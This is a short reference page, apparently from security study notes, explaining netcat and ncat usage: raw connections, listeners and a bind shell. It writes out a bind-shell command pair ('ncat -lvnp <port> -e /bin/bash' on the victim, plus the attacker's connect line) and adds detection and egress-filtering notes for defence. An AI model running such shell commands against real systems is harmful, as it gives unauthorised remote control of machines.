# netcat (nc / ncat)

A general-purpose TCP/UDP tool: connect, listen, transfer data. A building block for
**[reverse and bind shells](Concepts/Reverse-Shell)**.

> **`nc` vs `ncat`:** `ncat` (shipped with nmap) supports `-e` to attach a program (e.g. a shell)
> to the connection. The OpenBSD `nc` commonly does **not**. Know which one is installed.

### Connect to a host/port
```text
nc <target-ip> <port>
```
**What it does:** opens a raw connection to a port.
**Security use:** banner grabbing, manual service interaction, connectivity tests.

### Listen on a port
```text
nc -lvnp <port>
```
**What it does:** listening socket — `-l` listen, `-v` verbose, `-n` no DNS, `-p` port.
**Security use:** receiving end of a file transfer or a shell.

### Bind shell (victim listens, attacker connects)
```text
# on the VICTIM:
ncat -lvnp <port> -e /bin/bash
# on the ATTACKER:
ncat <victim-ip> <port>
```
**Security use:** works when a reverse callback is blocked but an inbound port is already open
through the firewall. `-e` (the shell) always goes on the **victim**.

### Notes
- Pick a `<port>` not already in use — check with `ss -tuln` (see **[Networking](Linux/Networking)**).
- **Detection / defence:** unexpected listeners and outbound connections show up in `ss`,
  `lsof -i`, and `netstat`. Egress filtering limits where a shell can call home.

Reference list of shell techniques: GTFOBins (`gtfobins.github.io`).
